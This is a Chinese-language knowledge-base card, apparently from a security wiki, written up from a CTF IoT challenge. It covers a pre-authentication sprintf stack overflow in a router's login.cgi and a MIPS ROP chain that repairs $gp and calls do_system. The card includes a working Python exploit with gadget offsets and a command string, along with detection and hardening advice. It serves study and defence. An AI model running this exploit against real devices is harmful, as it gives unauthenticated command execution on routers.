---
id: iot-inkon-login-cgi-goto-chidx-wlanurl-sprintf-overflow-mips-gp-rop
title: IoT inkon：lighttpd login.cgi 的 Goto_chidx 把 wlanUrl sprintf 进 0x80 栈缓冲区（未授权），MIPS32el ROP 修复 $gp 后借 libwebutil do_system 执行命令
type: scenario
domain: iot
path: iot
technique: mipsle-login-cgi-sprintf-overflow-gp-fix-rop
tags:
- iot
- firmware
- mips
- mipsel
- stack-overflow
- rop
- gp-register
- lighttpd
- cgi
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1038
  verified_at: '2026-12-10T10:39:43+08:00'
  notes: 已对照原文并补读全部16图（worker读7张）；check_csrf_referer、CONTENT_LENGTH>0x1f3限制、page分发到Goto_chidx、sprintf(v9[128],"%s?wlanidx=%d",wlanUrl)均与图03-07一致；GP=0崩溃(图08/09)、libwebutil+0x7970 lw gp/la do_system/jalr/move a0,s0 gadget(图10)、GOT do_system指针(图11)、最终cat flag得flag{flag_test}(图13)与exp一致；PoC与原文exp逐行对应，地址偏移已注明需按固件重新定位；$(s0)取自Goto_chidx的v6(strdup(wlanUrl))与IDA注释一致
url: /docs/iot/iot-inkon-login-cgi-goto-chidx-wlanurl-sprintf-overflow-mips-gp-rop/
draft: false
kb_aliases:
- IoT inkon
- login.cgi wlanUrl 栈溢出
- Goto_chidx sprintf 溢出
- MIPS $gp 修复 ROP
- libwebutil do_system gadget
- mipsle CGI ROP
---

## 一句话结论

IoT 题 inkon 的固件以 lighttpd 承载 `cgi-bin/login.cgi`（MIPS32 小端）：请求先过 Referer 白名单式 CSRF 检查与 `Content-Length <= 0x1f3` 限制，按 `page` 分发时 `Goto_chidx` 把用户可控的 `wlanUrl` 用 `sprintf` 写入 `char v9[128]` 栈缓冲区造成未授权栈溢出；利用时因 MIPS PIC 代码依赖 `$gp`、直接跳 libc gadget 会让 `$gp` 变为 0/不可写而崩溃，最终改用 libwebutil 内 `lw $gp, ...; la $t9, do_system; jalr $t9; move $a0, $s0` 的 gadget，从栈上装载有效 `$gp` 并以 `$s0` 指向命令串（`a;<cmd>;`）获得命令执行。

## 原理

- **CGI 分发与前置检查**：`login.cgi` 的 `main` 先做 `check_csrf_referer()`：读取 nvram 的 `SYS_DOMAIN1/SYS_DOMAIN2/lan_ipaddr`、WAN 口 IP 与 `MeshMode`，要求 `HTTP_REFERER` 非空且 `strstr` 命中任一允许值（否则返回 -1），再检查 POST 长度不超过 `0x1f3`；随后按 `page` 参数 `strcmp` 分发（test/login/logoff/Goto_chidx/sysinit/wifi_region 等）。
- **漏洞点**：`Goto_chidx` 中 `v5 = strdup(web_get("wlanIdxNum"))`、`v6 = strdup(web_get("wlanUrl"))`，`v3 = atoi(v5)`，随后 `sprintf(v9, "%s?wlanidx=%d", v6, v3)`——`v9` 仅为 `char[128]`，`wlanUrl` 完全可控且无长度校验，可溢出保存的 `$s0-$ra`；该页面不要求登录，属认证前远程栈溢出。
- **MIPS32 小端的执行流控制**：32 位 MIPS 的返回地址在 `$ra`，函数序言把 `$ra` 存到栈上，溢出覆盖该槽即可控制 PC。固件无 PIE/ASLR（或题目环境固定），libc 与 libwebutil 基址固定（exp 用 libc 0x77d7c000、libwebutil 0x77e1e000），可直接用绝对地址 ROP。
- **$gp 问题（本题关键）**：MIPS PIC 共享库通过 `$gp` 相对 GOT 寻址（典型序言 `li $gp, _GLOBAL_OFFSET_TABLE_+0x7FF0 - .; addu $gp, $t9`）。ROP 直接跳到函数中部会绕过序言，`$gp` 保持攻击者控制/残留值：实测跳到 libc gadget（`lw $gp,0x28($sp); lw $t9,-0x7f38($gp); jalr $t9`）后 `$gp` 变成不可写地址或 0，执行 `lw $t9,-0x7b10($gp)` 即崩（原文 GDB 截图 GP=0x0、PC 位于该 lw 指令）。
- **修复 $gp 的解法**：改用 libwebutil 中的 gadget `libwebutil+0x7970`：`lw $gp, 0xA8+var_80($sp); la $t9, do_system; jalr $t9; move $a0, $s0`——它从攻击者可控栈位置装载 `$gp`（exp 填 libwebutil+0x5d550，指向库内 GOT 邻域的可写/有效地址），调用库内 `do_system` 前把 `$a0` 设为 `$s0`；因此在链中布置 `$s0` 指向命令串即可执行。`do_system` 内部还会自行按 PIC 序言修正 `$gp`（`li $gp, _GLOBAL_OFFSET_TABLE_...; addu $gp,$t9`），比直接跳 libc `system` 稳定。
- **命令串形状**：命令写成 `a;<cmd>;\0`——`sprintf` 的固定后缀会给它拼上 `?wlanidx=%d`，`do_system` 经 shell 执行时 `a`/`?wlanidx=...` 报未找到不影响中间的命令执行。
- **调试技巧**：CGI 进程一闪而过，作者用"无限跳转法"（把某处改成 `b .` 自旋）卡住进程，再用 `gdbserver 192.168.102.145:1234 --attach PID` 远程 attach，配合宿主机映射（80/2222 端口）与 scp 上传脚本/换调试二进制。

## 触发条件

- 目标固件运行 lighttpd，`/cgi-bin/login.cgi` 可访问；本题镜像中该 CGI 未要求认证即可命中 `Goto_chidx` 分支。
- 请求通过 Referer 检查：`HTTP_REFERER` 不为空且包含 nvram 中 `SYS_DOMAIN1/2`、`lan_ipaddr` 或 WAN IP 之一（示例用 `Referer: wifi.wavlink.com`）。
- POST 体长度 ≤ `0x1f3`（0x1f3 足以完成 128 字节缓冲区 + 返回地址/参数链的溢出）。
- 目标 MIPS32 小端、地址固定（无 PIE/ASLR）；libc/libwebutil 基址与 gadget 偏移匹配（不同固件需重新定位）。

## 利用步骤

1. 解包固件/获取镜像，确认 `cpio-root/etc_ro/lighttpd/www/cgi-bin/login.cgi`，用 IDA/Ghidra 逆出 `main` 分发、`check_csrf_referer`、`Goto_chidx` 与栈布局（`v9[128]`）。
2. 起仿真环境（题目 run.sh + qemu），映射端口；用 scp 传脚本与 gdbserver。
3. 构造请求：POST `/cgi-bin/login.cgi`，头 `Referer: wifi.wavlink.com`，表单 `page=Goto_chidx`，`wlanUrl=<payload>`；payload 先填 128 字节到达 `v9` 之后，再布置返回地址/寄存器恢复槽。
4. ROP：以 libwebutil `do_system` gadget（`libwebutil+0x7970`）为跳板，栈上放置有效 `$gp`（如 `libwebutil+0x5d550`）与指向 `$s0` 命令串的指针，命令串 `a;<cmd>;\0`；若链需要多级返回，重复布置 gadget 与 `$gp`。
5. 发送请求，`do_system("a;<cmd>;?wlanidx=...")` 在设备上执行命令（原文最终拿到 shell/命令回显）。
6. 调试：对一闪而过的 CGI 用无限循环卡住进程后 `gdbserver --attach <PID>` 观察 `$gp/$ra/$sp`，按实际崩溃点调整 gadget 与 gp 值。

## PoC

```python
import requests
from pwn import *

libwebutil_base = 0x77e1e000
libc_base      = 0x77d7c000

fmt  = libwebutil_base + 0x578b8   # 库内 "%s" 指针（按 exp 布置）
rop  = libwebutil_base + 0x7970    # lw $gp,...; la $t9, do_system; jalr $t9; move $a0, $s0
gp   = libwebutil_base + 0x5d550   # 伪造有效 $gp
cmd  = b"a;id;\x00"                # 实际命令替换 id

payload  = b'a' * (140 - 12)       # 填满 v9[128] 并覆盖到返回地址区
payload += p32(fmt) + b"b" * 8
payload += p32(rop) + b"c" * 40 + p32(gp) + cmd

requests.post("http://192.168.102.145/cgi-bin/login.cgi",
              headers={"Referer": "wifi.wavlink.com"},
              data={"page": "Goto_chidx", "wlanUrl": payload})
```

```c
// 漏洞函数（伪代码）
char v9[128];
v5 = strdup(web_get("wlanIdxNum"));
v6 = strdup(web_get("wlanUrl"));
v3 = atoi(v5);
sprintf(v9, "%s?wlanidx=%d", v6, v3);   // 无长度校验 -> 栈溢出
```

地址/gadget 偏移为题目固件特定值，换固件需重新定位；仅用于授权环境。

## 变体与关联

- MIPS ROP 的 `$gp` 处理是本题最可复用点：与 [[binary-pwn-stack-dir505-my-cgi-content-length-overflow-mipseb-rop]]（D-Link DIR-505 mipseb，用 gadget 同时把 `$gp` 填为有效值 0x44ff10）思路一致，但本卡展示了 `$gp` 被置 0/不可写导致 libc gadget 失败后，改选**另一个共享库内自带 gp 装载的调用 gadget（do_system）**的解法与调试过程。
- 与 [[iot-cisco-rv110w-guest-logout-cgi-sscanf-stack-overflow-rce]]（MIPS CGI sscanf 溢出 + libc 跳板到栈上 shellcode）对比：同为固件 CGI 未授权栈溢出，本卡走 ROP 调库函数并处理 PIC $gp，而非 ret2stack。
- 同类 IoT CGI 卡（[[iot-netgear-r6700v3-circled-circleinfo-stack-overflow-rce]]、[[iot-tplink-ac1750-tdpserver-onemesh-sync-server-stack-overflow-rce]]、[[iot-wd-pr4100-login-mgr-cgi-preauth-stack-overflow-rce]] 等）展示了 sprintf/strcpy/memcpy 类溢出在固件 CGI 中的普遍性；本卡额外强调 Referer 白名单检查与长度上限这两个前置条件。
- 调试手法（无限跳转卡进程 + gdbserver attach）可复用于 fork/exec 型 CGI 的逆向调试。

## 检测与防御

- 固件开发：所有 `sprintf/strcpy` 改用 `snprintf/strncpy` 并按目标缓冲区大小截断；对 `wlanUrl` 等请求参数做长度与字符校验；CGI 全页面强制认证与会话校验，CSRF 用 token 而非 Referer 子串匹配。
- 编译加固：MIPS 固件启用 PIE/ASLR（如可行）、栈保护（canary）、RELRO，增加 ROP 难度。
- 检测：lighttpd/CGI 日志中 `page=Goto_chidx` 且 `wlanUrl` 超长（>0x80）、Referer 命中白名单后紧跟异常 POST 的请求；设备进程崩溃/重启异常。IoT 网关侧可部署对 CGI 参数长度的 WAF 规则。
- 响应：升级修复固件；暴露在公网的 `cgi-bin` 目录做访问控制与隔离。
